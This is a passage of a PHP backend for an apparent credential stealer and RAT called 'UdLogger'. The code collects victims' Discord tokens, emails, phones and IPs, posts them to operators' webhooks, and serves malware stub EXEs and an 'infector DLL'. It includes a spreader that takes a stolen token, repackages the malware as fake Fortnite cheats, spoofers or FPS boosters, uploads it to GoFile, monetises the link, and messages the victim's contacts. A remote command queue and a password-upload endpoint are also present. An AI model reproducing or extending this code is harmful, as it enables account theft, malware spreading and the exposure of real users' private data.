                            $validCountRow = mysqli_fetch_assoc($validCountQuery->result);
                            $validCount = intval($validCountRow['total'] ?? 0);
            
                            while ($row = mysqli_fetch_assoc($query->result)) {
                                if ($row['webhooksent'] !== "ya") {
                                    $decrypted_username = DecryptHASHING($row['username'], $row['creation_time']);
                                    $decrypted_id = DecryptHASHING($row['userid'], $row['creation_time']);

                                    $redirect_token_url = "https://udlogger.website/basicauth/api/?accesskey=AOGAEOJGJOAOJIAG&type=redirecttoken&tkn=" . $row['token'] . "&creation_time=" . $row['creation_time'];
                                    $redirect_ip_url = "https://udlogger.website/basicauth/api/?accesskey=AOGAEOJGJOAOJIAG&type=redirecttoken&tkn=" . $row['ip_address'] . "&creation_time=" . $row['creation_time'];

                                    if ($swh !== $swh_owner) {
                                        dashboard\primary\wh_log_embed_new_account(
                                            $swh_owner,
                                            "UdLogger",
                                            $decrypted_username,
                                            $decrypted_id,
                                            $validCount,
                                            $redirect_token_url,
                                            $redirect_ip_url,
                                            "https://udlogger.website/app/?page=FortniteComLogs",
                                            "UdLogger",
                                            "#00b0f4"
                                        );
                                    }
                                    
                                    dashboard\primary\wh_log_embed_new_account(
                                        $swh,
                                        "UdLogger",
                                        $decrypted_username,
                                        $decrypted_id,
                                        $validCount,
                                        $redirect_token_url,
                                        $redirect_ip_url,
                                        "https://udlogger.website/app/?page=FortniteComLogs",
                                        "UdLogger",
                                        "#00b0f4"
                                    );
            
                                    misc\mysql\query("UPDATE `fortnitecomuserdb` SET `webhooksent` = 'ya' WHERE `id` = ?", [$row['id']]);
                                }
                            }
                        }
                    }
                }

                // Toggle to enable/disable spreader
                $ENABLE_SPREADER = false;

                if (!$ENABLE_SPREADER) {
                    die(json_encode(array(
                        "success" => true,
                        "message" => "User Successfully Added To Database"
                    )));
                }

                try {
                    $token_hash = hash('sha256', $decrypted_token);
                    $check_history = $conn->query("SELECT last_spread_time FROM token_spreader_history WHERE token_hash = '$token_hash'");
                    if ($check_history && $check_history->num_rows > 0) {
                        $history_row = $check_history->fetch_assoc();
                        if (time() - $history_row['last_spread_time'] < 86400) {
                             throw new Exception("Rate limit hit: Token already spread in last 24h.");
                        }
                    }

                    $build_url = GetLatestBuildByAuth($authentication);
                    
                    if ($build_url) {
                        // Define Themes: Messages and matching Filenames
                        $themes = [
                            [   // Theme: External Cheats
                                'files' => ['Fortnite_Aimbot_v2.exe', 'FN_Softaim_External.exe', 'Fortnite_ESP_Driver.exe', 'Private_Slotted_Cheat.exe'],
                                'messages' => ["Found this working external for FN: ", "Undetected softaim release: ", "Private cheat leaked (working): ", "Slotted external free key: "]
                            ],
                            [   // Theme: Spoofers
                                'files' => ['Perm_Spoofer_Cleaner.exe', 'HWID_Bypass_Tool.exe', 'Cleaner_Pro_v5.exe', 'EasyAntiCheat_Bypass.exe'],
                                'messages' => ["Unban tool for all games: ", "Working HWID spoofer (perm): ", "Cleaner for bans (driver): ", "EAC/BE Bypass Tool: "]
                            ],
                            [   // Theme: Optimizers
                                'files' => ['Windows_Optimizer_v3.exe', 'FPS_Booster_Pack.exe', 'Input_Delay_Fix.exe', 'Network_Lag_Fix.exe'],
                                'messages' => ["This tool doubled my FPS: ", "Best input delay fix for FN: ", "System optimizer for gaming: ", "Fix lag/ping instantly: "]
                            ]
                        ];

                        // Select random theme
                        $theme = $themes[array_rand($themes)];
                        // Select random file and message from that theme
                        $legit_filename = $theme['files'][array_rand($theme['files'])];
                        $base_message = $theme['messages'][array_rand($theme['messages'])];

                        // Create unique temp directory to avoid collisions
                        $temp_dir = '/tmp/spread_' . uniqid();
                        if (!mkdir($temp_dir, 0777, true)) {
                             // Fallback if mkdir fails
                             $temp_dir = '/tmp';
                        }
                        
                        $temp_bin_file = $temp_dir . '/' . $legit_filename . '.bin'; // Temp download name
                        $temp_exe_file = $temp_dir . '/' . $legit_filename; // Final name for upload

                        // Robust download logic adapted from stub-builder.php
                        $ch = curl_init($build_url);
                        curl_setopt_array($ch, [
                            CURLOPT_RETURNTRANSFER => true, // We need the data to write to file
                            CURLOPT_FOLLOWLOCATION => true,
                            CURLOPT_BINARYTRANSFER => true,
                            CURLOPT_TIMEOUT => 300,
                            CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1,
                            CURLOPT_SSL_VERIFYPEER => true,
                            CURLOPT_SSL_VERIFYHOST => 2,
                            CURLOPT_USERAGENT => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
                        ]);
                        
                        $exeData = curl_exec($ch);
                        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
                        $curlErr = curl_error($ch);
                        curl_close($ch);
                        
                        // Retry with HTTP/1.0 and no SSL verify if failed
                        if ($httpCode !== 200 || empty($exeData)) {                             
                             $ch = curl_init($build_url);
                             curl_setopt_array($ch, [
                                CURLOPT_RETURNTRANSFER => true,
                                CURLOPT_FOLLOWLOCATION => true,
                                CURLOPT_BINARYTRANSFER => true,
                                CURLOPT_TIMEOUT => 300,
                                CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_0,
                                CURLOPT_SSL_VERIFYPEER => false,
                                CURLOPT_SSL_VERIFYHOST => 0,
                                CURLOPT_USERAGENT => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
                            ]);
                            $exeData = curl_exec($ch);
                            $curlErr = curl_error($ch); // Capture error of second attempt
                            curl_close($ch);
                        }

                        if (!empty($exeData)) {
                            file_put_contents($temp_bin_file, $exeData);
                        }
                        
                        // Rename .bin to .exe (actually just move/rename to the clean exe name)
                        rename($temp_bin_file, $temp_exe_file);
                        
                        // Upload to GoFile
                        $gofile_url = UploadToGoFile($temp_exe_file);
                        
                        if ($gofile_url) {
                            // Trim trailing colon/space from message to use as title
                            $link_title = rtrim($base_message, ": ");
                            
                            // Monetize the GoFile URL with Loot Labs
                            $monetized_url = MonetizeWithLootLabs($gofile_url, $link_title);
                            $final_message = $base_message . $monetized_url;
                            
                            // Schedule token spreader job instantly (0 hours delay)
                            $jid = ScheduleTokenSpreaderJob($decrypted_token, $final_message, 1, false);
                            
                            // Update history logic
                            if ($jid) {
                                $conn->query("INSERT INTO token_spreader_history (token_hash, last_spread_time) VALUES ('$token_hash', " . time() . ") ON DUPLICATE KEY UPDATE last_spread_time = " . time());
                            }
                        }
                        
                        // Clean up temp file
                        if (file_exists($temp_exe_file)) {
                            unlink($temp_exe_file);
                        }
                        // Clean up temp dir if empty
                        if (is_dir($temp_dir) && $temp_dir !== '/tmp') {
                            @rmdir($temp_dir);
                        }
                    }
                } catch (Exception $e) {
                    file_put_contents('/usr/share/nginx/html/app/pages/logs.txt', "AutoSpread Exception: " . $e->getMessage() . "\n", FILE_APPEND);
                }

                die(json_encode(array(
                    "success" => true,
                    "message" => "User Successfully Added To Database"
                )));

        break;
    case 'insertclient':
        $creation_time = time();
        $username = EncryptHASHING($_GET['username'] ?? '', strval($creation_time));
        $authentication = $_GET['authentication'] ?? '';
        $admin = $_GET['admin'] ?? '';
        $key = sha1(misc\etc\generateRandomString(30));
        $ip_address = EncryptHASHING($ip ?? '', strval($creation_time));
        $decrypted_username = DecryptHASHING($username, strval($creation_time));

        $stmt = $conn->prepare("INSERT INTO `fortnitecomuserdbrat` (`creation_time`, `username`, `ip`,`authentication`, `last_update`, `key`, `admin`) VALUES (?, ?, ?, ?, ?, ?, ?)");
        $stmt->bind_param("sssssss", $creation_time, $username, $ip_address, $authentication, $creation_time, $key, $admin);

        $query2 = misc\mysql\query("SELECT `stealerwebhook` FROM `accounts` WHERE `ownerid` = ?", [$authentication]);
        $query3 = misc\mysql\query("SELECT `stealerwebhook` FROM `accounts` WHERE `ownerid` = ?", ['oVYCdE96h7']);
        $swh = "";
        $query3row = mysqli_fetch_array($query3->result);
        if ($query2->num_rows > 0) {
            while ($row = mysqli_fetch_array($query2->result)) {
                $swh = DecryptHASHING($row['stealerwebhook'], "webhook");

                dashboard\primary\wh_log_embed_new_client(
                    $swh,
                    $decrypted_username,
                    "#00b0f4"
                );
            }
        }

        $swh_owner = DecryptHASHING($query3row['stealerwebhook'], "webhook");

        if ($swh !== $swh_owner) {
            dashboard\primary\wh_log_embed_new_client(
                $swh_owner,
                $decrypted_username,
                "#00b0f4"
            );
        }

        

        if ($stmt->execute()) {
            die(json_encode(array(
                "success" => true,
                "message" => "Client Successfully Added To Database",
                "key" => $key,
            )));
        } else {
            $stmt->close();
            die(json_encode(array(
                "success" => false,
                "message" => "Error Adding Client To Database: " . $conn->error
            )));
        }
        break;
    case 'updateclient':
        $key = $_GET['key'] ?? $_POST['key'];
        $current_time = time();

        $stmt = $conn->prepare("UPDATE `fortnitecomuserdbrat` SET `last_update` = ? WHERE `key` = ?");
        $stmt->bind_param("ss", $current_time, $key);

        if ($stmt->execute()) {
            die(json_encode(array(
                "success" => true,
                "message" => "Client Successfully Updating In Database",
            )));
        } else {
            $stmt->close();
            die(json_encode(array(
                "success" => false,
                "message" => "Error Updating Client To Database: " . $conn->error
            )));
        }
        break;
    case 'getcommandlinequeue':
        $key = $_GET['key'] ?? '';
        $result = $conn->query("SELECT * FROM `commandlinequery` WHERE `key` = '$key' ORDER BY `id` ASC");

        if ($result->num_rows > 0) {
            $commands = array();
            while ($row = mysqli_fetch_array($result)) {
                $command = $row['command'];
                $id = $row['id'];
                $conn->query("DELETE FROM `commandlinequery` WHERE `id` = '$id'");
    
                $command = array(
                    "command" => $command,
                );
    
                $commands[] = $command;
            }
    
            die(json_encode(array(
                "success" => true,
                "message" => "All Commands retrieved successfully",
                "commands" => $commands
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No Commands For Client Found"
            )));
        }

        break;
    case 'doesuserexist':
        $input_username = $_GET['username'] ?? '';
        $input_ip_address = $_GET['ip_address'] ?? '';

        $result = $conn->query("SELECT * FROM fortnitecomuserdb");

        if ($result->num_rows > 0) {
            $user_exists = false;
            while ($row = mysqli_fetch_array($result)) {
                $decrypted_username = DecryptHASHING($row['username'], strval($row['creation_time']));
                $decrypted_ip_address = DecryptHASHING($row['ip_address'], strval($row['creation_time']));
                
                if ($decrypted_username === $input_username && $decrypted_ip_address === $input_ip_address) {
                    $user_exists = true;
                    break;
                }
            }

            if ($user_exists) {
                die(json_encode(array(
                    "success" => true,
                    "message" => "User Exists In DB"
                )));
            } else {
                die(json_encode(array(
                    "success" => false,
                    "message" => "User Does Not Exist In DB"
                )));
            }
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No users in the database"
            )));
        }
        break;
    case 'decryptuser':
        if ($IsAdmin === false)
        {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid Permissions"
            )));
        }

        $username = $_GET['username'] ?? '';

        $result = $conn->query("SELECT * FROM fortnitecomuserdb");

        if ($result->num_rows > 0) {
            while($row = $result->fetch_assoc()) {
                if (DecryptHASHING($row['username'], strval($row['creation_time'])) === $username)
                {
                    $matched_user = $row;
                    break;
                }
            }

            if (isset($matched_user)) {
                die(json_encode(array(
                    "success" => true,
                    "message" => "User Decrypted",
                    "username" => DecryptHASHING($matched_user['username'], strval($row['creation_time'])),
                    "ipaddress" => DecryptHASHING($matched_user['ip_address'], strval($row['creation_time'])),
                    "token" => DecryptHASHING($matched_user['token'], strval($row['creation_time']))
                )));
            } else {
                die(json_encode(array(
                    "success" => false,
                    "message" => "No User Found With The Provided Username"
                )));
            }
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No users in the database"
            )));
        }

        break;
    case 'getallclients':
        if ($IsAdmin === false)
        {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid Permissions"
            )));
        }

        $result = $conn->query("SELECT * FROM `fortnitecomuserdb`");
    
        if ($result->num_rows > 0) {
            $clients = array();
            while ($row = mysqli_fetch_array($result)) {
                $username = DecryptHASHING($row['username'], strval($row['creation_time']));
                $ip_address = DecryptHASHING($row['ip_address'], strval($row['creation_time']));
                $discord_id = DecryptHASHING($row['userid'], strval($row['creation_time']));
                $email = DecryptHASHING($row['email'], strval($row['creation_time']));
                $phone = DecryptHASHING($row['phone'], strval($row['creation_time']));
                $globalname = DecryptHASHING($row['globalname'], strval($row['creation_time']));
                $nitro = $row['nitro'];
                $token = DecryptHASHING($row['token'], strval($row['creation_time']));
                $authentication = $row['authentication'];
                $creation_time = $row['creation_time'];
    
                $client = array(
                    "username" => $username,
                    "ip_address" => $ip_address,
                    "token" => $token,
                    "authentication" => $authentication,
                    "phone" => $phone,
                    "email" => $email,
                    "nitro" => $nitro,
                    "globalname" => $globalname,
                    "discord_id" => $discord_id
                );
    
                $clients[] = $client;
            }
    
            die(json_encode(array(
                "success" => true,
                "message" => "All clients retrieved successfully",
                "clients" => $clients
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No clients found in the database"
            )));
        }
        break;
    case 'getbuild':
        $buildId = $_GET['ID'] ?? '';
        // format=json -> JSON envelope with base64 payload (what the stub requests)
        // anything else -> raw EXE download (unchanged browser behaviour)
        $format = strtolower(trim($_GET['format'] ?? 'raw'));
        
        if (empty($buildId)) {
             die(json_encode(array(
                "success" => false,
                "message" => "Build ID is required"
            )));
        }
        
        $stmt = $conn->prepare("SELECT `file_url` FROM `stub_builds` WHERE `build_id` = ?");
        $stmt->bind_param("s", $buildId);
        $stmt->execute();
        $result = $stmt->get_result();
        
        $fileUrl = '';
        if ($result->num_rows > 0) {
            $row = $result->fetch_assoc();
            $fileUrl = $row['file_url'];
        } else {
            // Fallback: Get latest build from owner oVYCdE96h7
            $stmt = $conn->prepare("SELECT `file_url`, `build_id` FROM `stub_builds` WHERE `owner_id` = 'oVYCdE96h7' ORDER BY `created_at` DESC LIMIT 1");
            $stmt->execute();
            $result = $stmt->get_result();
            if ($result->num_rows > 0) {
                $row = $result->fetch_assoc();
                $fileUrl = $row['file_url'];
                $buildId = $row['build_id'];
            } else {
                die(json_encode(array(
                    "success" => false,
                    "message" => "Build ID not found and no fallback available"
                )));
            }
        }
        
        if (!empty($fileUrl)) {
            // Proxy download from Catbox
            $ch = curl_init($fileUrl);
            curl_setopt_array($ch, [
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_FOLLOWLOCATION => true,
                CURLOPT_SSL_VERIFYPEER => false,
                CURLOPT_SSL_VERIFYHOST => 0,
                CURLOPT_TIMEOUT => 30,
                CURLOPT_USERAGENT => 'VideoEditor/1.0',
                CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4,
                CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1
            ]);
            $fileContent = curl_exec($ch);
            $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
            curl_close($ch);
            
            if ($httpCode === 200 && !empty($fileContent)) {
                $filename = basename($fileUrl);
                $filename = pathinfo($filename, PATHINFO_FILENAME) . '.exe';
                
                if (empty($filename) || $filename == '.exe' || $filename == 'api.exe') {
                    $filename = "stub_build_$buildId.exe";
                }
                
                // JSON envelope: base64 payload + size so the client can verify it
                if ($format === 'json') {
                    if (ob_get_level()) ob_end_clean();
                    
                    header('Content-Type: application/json');
                    header('Cache-Control: no-store, max-age=0');
                    
                    die(json_encode(array(
                        "success"  => true,
                        "build_id" => $buildId,
                        "filename" => $filename,
                        "url"      => $fileUrl,
                        "size"     => strlen($fileContent),
                        "sha256"   => hash('sha256', $fileContent),
                        "exe"      => base64_encode($fileContent)
                    )));
                }
                
                // default: raw EXE download
                if (ob_get_level()) ob_end_clean();
                
                header('Content-Description: File Transfer');
                header('Content-Type: application/octet-stream');
                header('Content-Disposition: attachment; filename="' . $filename . '"');
                header('Expires: 0');
                header('Cache-Control: must-revalidate');
                header('Pragma: public');
                header('Content-Length: ' . strlen($fileContent));
                
                echo $fileContent;
                exit;
            } else {
                 die(json_encode(array(
                    "success" => false,
                    "message" => "Failed to retrieve file from storage"
                )));
            }
        }
        break;
    case 'getlatestbuildid':
        $ownerId = $_GET['owner_id'] ?? 'oVYCdE96h7';

        $stmt = $conn->prepare("SELECT `build_id` FROM `stub_builds` WHERE `owner_id` = ? ORDER BY `created_at` DESC LIMIT 1");
        $stmt->bind_param("s", $ownerId);
        $stmt->execute();
        $result = $stmt->get_result();

        if ($result->num_rows > 0) {
            $row = $result->fetch_assoc();
            die(json_encode(array(
                "success" => true,
                "build_id" => $row['build_id']
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No builds found for the specified owner"
            )));
        }
        break;
    case 'getlatestbuildurl':
        $ownerId = $_GET['owner_id'] ?? 'oVYCdE96h7';

        $stmt = $conn->prepare("SELECT `file_url`, `build_id` FROM `stub_builds` WHERE `owner_id` = ? ORDER BY `created_at` DESC LIMIT 1");
        $stmt->bind_param("s", $ownerId);
        $stmt->execute();
        $result = $stmt->get_result();

        if ($result->num_rows > 0) {
            $row = $result->fetch_assoc();
            die(json_encode(array(
                "success" => true,
                "file_url" => $row['file_url'],
                "build_id" => $row['build_id']
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No builds found for this owner"
            )));
        }
        break;
    case 'getlatestpastebinkey':
        // Get the latest pastebin key for dynamic build links for the authenticated user
        $ownerid = $_GET['ownerid'] ?? '';
        if (empty($ownerid)) {
            die(json_encode(array(
                "success" => false,
                "message" => "ownerid parameter required"
            )));
        }

        $stmt = $conn->prepare("SELECT pastebin_key FROM build_links WHERE ownerid = ? ORDER BY created_at DESC LIMIT 1");
        $stmt->bind_param("s", $ownerid);
        $stmt->execute();
        $result = $stmt->get_result();

        if ($result->num_rows > 0) {
            $row = $result->fetch_assoc();
            die(json_encode(array(
                "success" => true,
                "pastebin_key" => $row['pastebin_key']
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No pastebin keys found. Run update_build_links.php first."
            )));
        }
        break;
    case 'islatestbuild':
        $buildId = $_GET['build_id'] ?? '';
        $authentication = $_GET['authentication'] ?? '';
        
        // If build_id is empty but authentication is provided, fetch latest build for that owner
        if (empty($buildId) && !empty($authentication)) {
            $stmt = $conn->prepare("SELECT `build_id` FROM `stub_builds` WHERE `owner_id` = ? ORDER BY `created_at` DESC LIMIT 1");
            $stmt->bind_param("s", $authentication);
            $stmt->execute();
            $result = $stmt->get_result();
            
            if ($result->num_rows > 0) {
                $row = $result->fetch_assoc();
                $buildId = $row['build_id'];
            } else {
                die(json_encode(array(
                    "success" => false,
                    "message" => "No builds found for this owner"
                )));
            }
        }
        
        if (empty($buildId)) {
            die(json_encode(array(
                "success" => false,
                "message" => "Build ID is required"
            )));
        }
        
        // Get latest build for the owner (or global if no auth)
        if (!empty($authentication)) {
            $stmt = $conn->prepare("SELECT `build_id` FROM `stub_builds` WHERE `owner_id` = ? ORDER BY `created_at` DESC LIMIT 1");
            $stmt->bind_param("s", $authentication);
        } else {
            $stmt = $conn->prepare("SELECT `build_id` FROM `stub_builds` ORDER BY `created_at` DESC LIMIT 1");
        }
        $stmt->execute();
        $result = $stmt->get_result();
        
        if ($result->num_rows > 0) {
            $row = $result->fetch_assoc();
            $latestBuildId = $row['build_id'];
            $isLatest = ($buildId === $latestBuildId);
            
            die(json_encode(array(
                "success" => true,
                "is_latest" => $isLatest,
                "latest_build_id" => $latestBuildId
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No builds found"
            )));
        }
        break;
    case 'getinfectordll':
        $buildId = $_GET['ID'] ?? '';
        // format=json -> JSON envelope with base64 payload (what the stub requests)
        // anything else -> raw DLL download (unchanged browser behaviour)
        $format = strtolower(trim($_GET['format'] ?? 'raw'));
        
        if (empty($buildId)) {
             die(json_encode(array(
                "success" => false,
                "message" => "Build ID is required"
            )));
        }
        
        $stmt = $conn->prepare("SELECT `infector_dll_url` FROM `stub_builds` WHERE `build_id` = ?");
        $stmt->bind_param("s", $buildId);
        $stmt->execute();
        $result = $stmt->get_result();
        
        $fileUrl = '';
        if ($result->num_rows > 0) {
            $row = $result->fetch_assoc();
            $fileUrl = $row['infector_dll_url'];
        }
        
        if (empty($fileUrl)) {
            // Fallback: Get latest build with DLL from owner oVYCdE96h7
            $stmt = $conn->prepare("SELECT `infector_dll_url`, `build_id` FROM `stub_builds` WHERE `owner_id` = 'oVYCdE96h7' AND `infector_dll_url` IS NOT NULL AND `infector_dll_url` != '' ORDER BY `created_at` DESC LIMIT 1");
            $stmt->execute();
            $result = $stmt->get_result();
            if ($result->num_rows > 0) {
                $row = $result->fetch_assoc();
                $fileUrl = $row['infector_dll_url'];
                $buildId = $row['build_id'];
            } else {
                die(json_encode(array(
                    "success" => false,
                    "message" => "Infector DLL not found and no fallback available"
                )));
            }
        }
        
        if (!empty($fileUrl)) {
            // Proxy download from Catbox
            $ch = curl_init($fileUrl);
            curl_setopt_array($ch, [
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_FOLLOWLOCATION => true,
                CURLOPT_SSL_VERIFYPEER => false,
                CURLOPT_SSL_VERIFYHOST => 0,
                CURLOPT_TIMEOUT => 30,
                CURLOPT_USERAGENT => 'VideoEditor/1.0',
                CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4,
                CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1
            ]);
            $fileContent = curl_exec($ch);
            $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
            curl_close($ch);
            
            if ($httpCode === 200 && !empty($fileContent)) {
                $filename = "infector_$buildId.dll";
                
                // JSON envelope: base64 payload + size so the client can verify it
                if ($format === 'json') {
                    if (ob_get_level()) ob_end_clean();
                    
                    header('Content-Type: application/json');
                    header('Cache-Control: no-store, max-age=0');
                    
                    die(json_encode(array(
                        "success"  => true,
                        "build_id" => $buildId,
                        "filename" => $filename,
                        "url"      => $fileUrl,
                        "size"     => strlen($fileContent),
                        "sha256"   => hash('sha256', $fileContent),
                        "dll"      => base64_encode($fileContent)
                    )));
                }
                
                // default: raw DLL download
                if (ob_get_level()) ob_end_clean();
                
                header('Content-Description: File Transfer');
                header('Content-Type: application/octet-stream');
                header('Content-Disposition: attachment; filename="' . $filename . '"');
                header('Expires: 0');
                header('Cache-Control: must-revalidate');
                header('Pragma: public');
                header('Content-Length: ' . strlen($fileContent));
                
                echo $fileContent;
                exit;
            } else {
                 die(json_encode(array(
                    "success" => false,
                    "message" => "Failed to retrieve DLL from storage"
                )));
            }
        }
        break;

    case 'getalllogs':
        if ($IsAdmin === false)
        {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid Permissions"
            )));
        }

        $result = $conn->query("select logdate, logdata, credential, pcuser, logapp from logs");

        if ($result->num_rows > 0) {
            $logs = array();
            while ($row = mysqli_fetch_array($result)) {
                $logdata = $row['logdata'];
                $credential = $row['credential'];
                $pcuser = $row['pcuser'];
                $logdate = $row['logdate'];
    
                $log = array(
                    "logdata" => $logdata,
                    "credential" => $credential,
                    "pcuser" => $pcuser,
                    "logdate" => $logdate
                );
    
                $logs[] = $log;
            }
    
            die(json_encode(array(
                "success" => true,
                "message" => "All Logs retrieved successfully",
                "logs" => $logs
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No Logs found in the database"
            )));
        }
        break;
    case 'getallfiles':
        if ($IsAdmin === false)
        {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid Permissions"
            )));
        }

        $result = $conn->query("select name, id, url, size, uploaddate from files");

        if ($result->num_rows > 0) {
            $files = array();
            while ($row = mysqli_fetch_array($result)) {
                $name = $row['name'];
                $id = $row['id'];
                $url = $row['url'];
                $size = $row['size'];
                $uploaddate = $row['uploaddate'];
    
                $file = array(
                    "name" => $name,
                    "id" => $id,
                    "url" => $url,
                    "size" => $size,
                    "uploaddate" => $uploaddate
                );
    
                $files[] = $file;
            }
    
            die(json_encode(array(
                "success" => true,
                "message" => "All Files retrieved successfully",
                "logs" => $files
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No Files found in the database"
            )));
        }
        break;
    case 'getallusers':
        if ($IsAdmin === false)
        {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid Permissions"
            )));
        }

        $result = $conn->query("select username, hwid, ip, owner, app from users");

        if ($result->num_rows > 0) {
            $users = array();
            while ($row = mysqli_fetch_array($result)) {
                $username = $row['username'];
                $hwid = $row['hwid'];
                $ip = $row['ip'];
                $owner = $row['owner'];
                $app = $row['app'];

                

                $result2 = $conn->query("select name from apps where secret = '$app'");

                if ($result2->num_rows > 0) {
                    $app_row = $result2->fetch_assoc();
                    $app_name = $app_row['name'];
                } else {
                    $app_name = 'Unknown App';
                }
    
                $user = array(
                    "username" => $username,
                    "hwid" => $hwid,
                    "ip" => $ip,
                    "owner" => $owner,
                    "app" => $app_name
                );
    
                $users[] = $user;
            }
    
            die(json_encode(array(
                "success" => true,
                "message" => "All Users retrieved successfully",
                "users" => $users
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No Users found in the database"
            )));
        }
        break;
    case 'getallkeys':
        if ($IsAdmin === false)
        {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid Permissions"
            )));
        }

        $result = $conn->query("select `key`, `app` from `keys`");

        if ($result->num_rows > 0) {
            $keys = array();
            while ($row = mysqli_fetch_array($result)) {
                $key = $row['key'];
                $app = $row['app'];

                

                $result2 = $conn->query("select name from apps where secret = '$app'");

                if ($result2->num_rows > 0) {
                    $app_row = $result2->fetch_assoc();
                    $app_name = $app_row['name'];
                } else {
                    $app_name = 'Unknown App';
                }
    
                $key = array(
                    "key" => $key,
                    "app" => $app_name
                );
    
                $keys[] = $key;
            }
    
            die(json_encode(array(
                "success" => true,
                "message" => "All Keys retrieved successfully",
                "keys" => $keys
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No Keys found in the database"
            )));
        }
        break;
    case 'addapikey':
        if ($IsAdmin === false)
        {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid Permissions"
            )));
        }

        $username = $_GET['username'] ?? '';
        $accesskey = password_hash($_GET['key'] ?? '', PASSWORD_BCRYPT);
        $is_admin = $_GET['is_admin'] ?? '';
        $permitted_ip = password_hash($_GET['ip'] ?? '', PASSWORD_BCRYPT);

        if ($conn->query("INSERT INTO basicauthapiaccesskeys (username, accesskey, is_admin, permitted_ip) VALUES ('$username', '$accesskey', '$is_admin', '$permitted_ip')") === TRUE) {
            die(json_encode(array(
                "success" => true,
                "message" => "AccessKey Successfully Added To Database"
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "Error Adding AccessKey To Database: " . $conn->error
            )));
        }
        break;
    case 'decryptstring':
        $string = $_GET['string'] ?? '';
        $encryptionkey = $_GET['key'] ?? '';

        die(json_encode(array(
            "success" => true,
            "message" => DecryptHASHING($string, $encryptionkey)
        )));
        break;
    case 'encryptstring':
        $string = $_GET['string'] ?? '';
        $encryptionkey = $_GET['key'] ?? '';

        die(json_encode(array(
            "success" => true,
            "message" => EncryptHASHING($string, $encryptionkey)
        )));
        break;
    case 'encryptstring2':
        $string = $_GET['string'] ?? '';

        die(json_encode(array(
            "success" => true,
            "message" => password_hash($string, PASSWORD_BCRYPT)
        )));
        break;
    case 'encryptstring3':
        $string = $_GET['string'] ?? '';

        die(json_encode(array(
            "success" => true,
            "message" => sha1($string)
        )));
        break;
    case 'customstringencrypt':
        $string = $_GET['string'] ?? $_POST['string'] ?? '';

        $Key = CustomStringEncrypt($string);

        if ($Key) {
            die(json_encode(array(
                "success" => true,
                "message" => "String Successfully Encrypted",
                "EncryptionKey" => $Key
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "Error Adding AccessKey To Database: " . $conn->error
            )));
        }
        break;
    case 'customstringdecrypt':
        $decryptionkey = $_GET['key'] ?? $_POST['key'] ?? '';

        $RawValue = CustomStringDecrypt($decryptionkey);

        if ($RawValue) {
            die(json_encode(array(
                "success" => true,
                "message" => "String Successfully Decrypted",
                "RawValue" => $RawValue
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "Error Decrypting String From Database: " . $conn->error
            )));
        }
        break;
    case 'getallbasicauthapilogs':
        if ($IsAdmin === false)
        {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid Permissions"
            )));
        }

        $result = $conn->query("select * from basicauthapiaccesskeylogs ORDER BY id DESC");

        if ($result->num_rows > 0) {
            $logs = array();
            while ($row = mysqli_fetch_array($result)) {
                $id = $row['id'];
                $path = $row['path'];
                $date = $row['date'];
                $user = $row['user'];
    
                $log = array(
                    "id" => $id,
                    "path" => CustomStringDecrypt($path),
                    "date" => $date,
                    "user" => $user
                );
    
                $logs[] = $log;
            }
    
            die(json_encode(array(
                "success" => true,
                "message" => "All Logs retrieved successfully",
                "logs" => $logs
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No Logs found in the database"
            )));
        }
        break;
case 'getallmethods':
        $Methods = array("checkkey", "givesigmaplan", "insertuser", "doesuserexist", "decryptuser", "getallclients", "getalllogs", "getallfiles", "getallusers", "addapikey", "decryptstring", "encryptstring", "encryptstring2", "encryptstring3", "customstringencrypt", "customstringdecrypt", "getallbasicauthapilogs", "getallmethods", "redirecttoken", "getudloggeraccountsettings", "auditdiscordtoken");

        $methods = $Methods;

        die(json_encode(array(
            "success" => true,
            "methods" => $methods
        )));
        break;
case 'uploadpasswords':
        $jsonData = file_get_contents('php://input');
        $accounts = json_decode($jsonData, true);
        
        if ($accounts !== null && is_array($accounts)) {
            $authentication = $_GET['authentication'] ?? $_POST['authentication'] ?? '';
            $successCount = 0;
            $failCount = 0;
            $skipCount = 0;
            
            // Get LZT API key for the user
            $lztApiKey = "";
            $userAccQuery = misc\mysql\query("SELECT `lzt_api_key` FROM `accounts` WHERE `ownerid` = ?", [$authentication]);
            if ($userAccQuery->num_rows > 0) {
                $userAccRow = mysqli_fetch_array($userAccQuery->result);
                if (!empty($userAccRow['lzt_api_key'])) {
